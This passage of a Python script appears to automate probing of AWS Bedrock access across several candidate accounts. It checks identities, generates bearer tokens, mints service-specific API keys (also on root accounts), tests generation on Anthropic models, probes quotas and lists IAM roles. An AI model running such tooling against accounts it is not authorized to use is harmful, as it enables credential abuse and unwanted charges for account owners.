    c2, e2, _t2, raw2, via2 = parse_op_stream(fp)
    chk(c2 == 0, "fp_uuid_excluded")
    chk(not s05_gate(c2, e2, via2), "fp_gate_false")
    chk(raw2.startswith("{"), "raw_first2k_present")
    chk(len(_longest_old(fp)) == 36, "old_chain_fp_36_reproduced")

    # 4) Error event surfacing
    try:
        parse_op_stream({"optimizedPrompt": {"Events": [
            {"accessDeniedException": {"message": "no identity-based policy"}}]}})
        chk(False, "err_event_raise")
    except OpStreamErr:
        chk(True, "err_event_raise")

    # 5) Canonical token-gen shape (offline, fake credentials)
    # 3b) FIX2b: real AWS response observed in run 47631429736 - ONE
    #     optimizedPromptEvent (plus analyzePromptEvent), textPrompt 16724 chars.
    real1 = {"ResponseMetadata": {"RequestId": "12345678-1234-1234-1234-123456789abc"},
             "optimizedPrompt": {"Events": [
                {"analyzePromptEvent": {"message": "Analysis of your prompt is complete"}},
                {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "Q" * 16724}}}}]}}
    c3, e3, _t3, _r3, via3 = parse_op_stream(real1)
    chk(c3 == 16724 and e3 == 1 and via3 == "textPrompt", "real_1ev_parse")
    chk(s05_gate(c3, e3, via3), "gate_real_1ev_true")
    chk(not s05_gate(16000, 1, "direct"), "gate_legacy_direct_false")
    chk(not s05_gate(0, 2, "textPrompt"), "gate_zero_chars_false")
    tok = _inline_sigv4_token("AKIA" + "A" * 16, "b" * 40, "us-east-1")
    chk(tok.startswith("bedrock-api-key-"), "tok_prefix")
    rawt = base64.b64decode(tok[len("bedrock-api-key-"):]).decode()
    chk(len(tok) == 460, "tok_len_460")
    chk(rawt.startswith("bedrock.amazonaws.com/?Action=CallWithBearerToken"),
        "tok_host_action")
    chk(rawt.endswith("&Version=1"), "tok_version")
    chk("&X-Amz-SignedHeaders=host" in rawt and "X-Amz-Expires=43200" in rawt,
        "tok_params")

    # 6) Target matching incl fable-5 (catalog uses anthropic.claude-fable-5)
    ids = ["anthropic.claude-opus-5-5", "anthropic.claude-fable-5", "deepseek.v3.1"]
    tg = match_targets(ids)
    chk(OPUS in tg["opus_5_5"] and FABLE in tg["fable_5"], "target_match")
    chk("deepseek.v3.1" not in (tg["opus_5_5"] + tg["fable_5"] + tg["fable_5_2"]),
        "target_neg")

    # 7) Judge fixtures
    base_ok = {"intent": 1, "t0": 0, "s0": [{"acct": "1", "ok": True, "acct_match": True}],
               "s05": [{"acct": "1", "ok": True, "chars": 10, "events": 2}],
               "s1": {"token_gen": {"ok": True}, "precheck": [{"http": 200, "n": 63}]},
               "s2": [{"lane": "tokengen", "region": "us-east-1", "http": 200, "n": 63}],
               "s3": [{"lane": "tokengen", "model": OPUS,
                       "path": "/anthropic/v1/messages", "http": 200,
                       "nonce_ok": True, "message": "", "region": "us-east-1"}],
               "s4": [], "s4b": [], "s5": {}, "s6": {}}
    chk(judge_state(base_ok)["verdict"] == "MANTLE_OP200_CHANNEL_OK", "judge_channel_ok")
    st_g = dict(base_ok)
    st_g["s3"] = [{"lane": "tokengen", "model": OPUS, "path": "/anthropic/v1/messages",
                   "http": 403, "nonce_ok": False,
                   "message": "permission_error: model is not available for this account"}]
    chk(judge_state(st_g)["verdict"] == "MANTLE_OP200_GATED", "judge_gated")
    st_d = dict(base_ok)
    st_d["s1"] = {"token_gen": {"ok": True}, "precheck": [{"http": 401, "n": 0}]}
    st_d["s2"], st_d["s3"] = [], []
    chk(judge_state(st_d)["verdict"] == "BLOCKED(device)", "judge_device_precheck")

    print(json.dumps({"SELFTEST": "PASS" if not fails else "FAIL", "fails": fails},
                     ensure_ascii=False))
    return 0 if not fails else 2

def fire():
    ensure_out()
    cands = load_cands()
    dump("state.json", STATE)
    log("fire start n=%d t0=%d now=%d" % (len(cands), T0, int(time.time())))
    if not cands:
        STATE["verdict_hint"] = "no_cands"
        dump("state.json", STATE)
        print(json.dumps({"FIRE_ABORT": "no_cands"}))
        return

    # ---- S0: STS x3 (account exact) ----
    for c in cands:
        STATE["s0"].append(sts_identity(c, "S0"))
        dump("state.json", STATE)

    # ---- bounded wait to T0 (<=90s per sleep; step timeout 2500s) ----
    while time.time() < T0:
        d = min(90, max(1, T0 - time.time()))
        time.sleep(d)
    log("T0 reached " + utc())

    # ---- S0.5: FIXED OP smoke on ALL live candidates (3/3, no early break) ----
    live = [c for c in cands
            if any(x.get("acct") == c["acct"] and x.get("ok") and x.get("acct_match")
                   for x in STATE["s0"])]
    if not live:
        live = cands
    for c in live:
        r = op_smoke(c, "S0.5:" + c["acct"], retries=1)
        r["acct"] = c["acct"]
        STATE["s05"].append(r)
        dump("state.json", STATE)
    sel = None
    for c in live:
        if any(x.get("acct") == c["acct"] and x.get("ok") for x in STATE["s05"]):
            sel = c
            break
    if not sel:
        STATE["verdict_hint"] = "no_op200_after_fixed_smoke"
        dump("state.json", STATE)
        dump("judge.json", judge_state(STATE))
        print(json.dumps({"FIRE_STOP": "no_op200"}))
        return

    # ---- S1: canonical token-gen + mantle /v1/models us-east-1 precheck ----
    s1 = STATE.setdefault("s1", {})
    s1.setdefault("precheck", [])
    tok_e1, pre_ok = "", False
    for attempt in range(4):  # initial + up to 3 retries x 90s propagation
        tg_rec, tok = token_gen(sel, "us-east-1")
        s1["token_gen"] = tg_rec
        dump("state.json", STATE)
        if not tok:
            break
        tok_e1 = tok
        m = models_call("us-east-1", tok, "tokengen", "S1-precheck")
        m["attempt"] = attempt
        s1["precheck"].append(m)
        dump("state.json", STATE)
        if m.get("http") == 200 and (m.get("n") or 0) > 0:
            pre_ok = True
            break
        if m.get("http") == 401 and attempt < 3:
            log("precheck 401 (attempt %d), 90s propagation wait" % attempt)
            time.sleep(90)
            continue
        break
    if not pre_ok:
        STATE["verdict_hint"] = "token_gen_precheck_failed"
        dump("state.json", STATE)
        dump("judge.json", judge_state(STATE))
        print(json.dumps({"FIRE_STOP": "precheck_failed"}))
        return

    # ---- S1b: SSC ABSK (root => exactly one create attempt, recorded; user => create->reset) ----
    ssc_secret, ssc_rec = mint_ssc(sel, sel.get("arn") or "")
    s1["ssc"] = ssc_rec
    dump("state.json", STATE)
    ssc_tok = ssc_secret or ""
    if ssc_tok:
        p0 = models_call("us-east-1", ssc_tok, "ssc", "S1-ssc-precheck")
        s1.setdefault("ssc_precheck", []).append(p0)
        dump("state.json", STATE)
        if not (p0.get("http") == 200 and (p0.get("n") or 0) > 0):
            log("ssc t0 not ready, 240s propagation wait")
            time.sleep(240)
            p1 = models_call("us-east-1", ssc_tok, "ssc", "S1-ssc-precheck")
            s1["ssc_precheck"].append(p1)
            dump("state.json", STATE)

    # ---- S2: catalogs (per-region token-gen scope; SSC us-east-1 only) ----
    for region in REGIONS:
        tok = tok_e1
        if region != "us-east-1":
            _, tok = token_gen(sel, region)
        if tok:
            STATE["s2"].append(models_call(region, tok, "tokengen", "S2"))
        if region == "us-east-1" and ssc_tok:
            STATE["s2"].append(models_call(region, ssc_tok, "ssc", "S2-SSC"))
        dump("state.json", STATE)

    # ---- S2D: model detail (us-east-1) ----
    for mid in (OPUS, FABLE):
        STATE["s2d"].append(detail_call("us-east-1", tok_e1, mid, "S2D"))
        dump("state.json", STATE)

    # ---- S3: generation matrix {token-gen,SSC?} x {opus,fable} x {messages,chat} ----
    alive = set()
    for r in STATE["s2"]:
        if r.get("http") == 200 and (r.get("n") or 0) > 0:
            alive.add(r.get("lane"))
    lanes = []
    if "tokengen" in alive:
        lanes.append(("tokengen", tok_e1))
    if "ssc" in alive and ssc_tok:
        lanes.append(("ssc", ssc_tok))
    if not lanes:
        lanes = [("tokengen", tok_e1)]
    n = 0
    for lane, tok in lanes:
        for model in (OPUS, FABLE):
            for path in ("/anthropic/v1/messages", "/v1/chat/completions"):
                n += 1
                nonce = "MANTLEOP2-772930-%s-%d-%d" % (lane, n, int(time.time()) % 100000)
                row = gen_shot(tok, lane, model, path, nonce, max_tokens=48)
                row["nonce"] = nonce
                STATE["s3"].append(row)
                dump("state.json", STATE)

    # ---- S4: SigV4 classic InvokeModel control ----
    STATE["s4"].append(sigv4_control(sel))
    dump("state.json", STATE)

    # ---- S4b: bearer direct bedrock-runtime 1-2 shots ----
    for i in range(2):
        nonce = "MANTLEOP2-772930-RT-%d-%d" % (i, int(time.time()) % 100000)
        STATE["s4b"].append(runtime_bearer_shot(
            tok_e1, "us-east-1", OPUS, nonce, "/v1/chat/completions", 4000))
        dump("state.json", STATE)

    # ---- S5: quota/bucket probe only if S3 produced a 200+nonce ----
    ok_gens = [g for g in STATE["s3"] if g.get("http") == 200 and g.get("nonce_ok")]
    if ok_gens:
        first = ok_gens[0]
        win_tok = tok_e1
        for lane, tok in lanes:
            if lane == first.get("lane"):
                win_tok = tok
        STATE["s5"] = s5_probe(win_tok, first.get("model", OPUS))
        dump("state.json", STATE)
        STATE["s5"]["op_burst"] = op_burst(sel, n=6, size=2000)
        dump("state.json", STATE)

    # ---- S6: iam:ListRoles 1 page only (no AssumeRole; root cannot) ----
    STATE["s6"] = s6_roles(sel)
    dump("state.json", STATE)

    j = judge_state(STATE)
    STATE["verdict"] = j
    STATE["finished"] = utc()
    dump("state.json", STATE)
    dump("judge.json", j)
    log("fire done verdict=%s sub=%s" % (j.get("verdict"), j.get("sub")))
    print(json.dumps({"FIRE_OK": True, "verdict": j.get("verdict"), "sub": j.get("sub")}))

def judge_cmd():
    st = json.load(open(os.path.join(OUT, "state.json"), encoding="utf-8"))
    v = judge_state(st)
    dump("verdict.json", v)
    print(json.dumps({"verdict": v.get("verdict"), "sub": v.get("sub"),
                      "counts": v.get("counts")}, ensure_ascii=False))


def sum_cmd():
    ensure_out()
    try:
        st = json.load(open(os.path.join(OUT, "state.json"), encoding="utf-8"))
    except Exception:
        print(json.dumps({"no_state": True}))
        return
    v = st.get("verdict") or {}
    print(json.dumps({"intent": INTENT, "verdict": v.get("verdict"), "sub": v.get("sub"),
                      "counts": v.get("counts"), "takes": st.get("takes"),
                      "finished": st.get("finished")}, ensure_ascii=False))


if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else "fire"
    if cmd == "preflight":
        preflight()
    elif cmd == "selftest":
        sys.exit(selftest())
    elif cmd == "fire":
        try:
            fire()
        except Exception:
            ensure_out()
            tb = traceback.format_exc()
            open(os.path.join(OUT, "trace.txt"), "w", encoding="utf-8").write(tb)
            print(tb, flush=True)
            sys.exit(1)
    elif cmd == "judge":
        judge_cmd()
    elif cmd == "sum":
        sum_cmd()
    else:
        raise SystemExit("unknown cmd " + cmd)
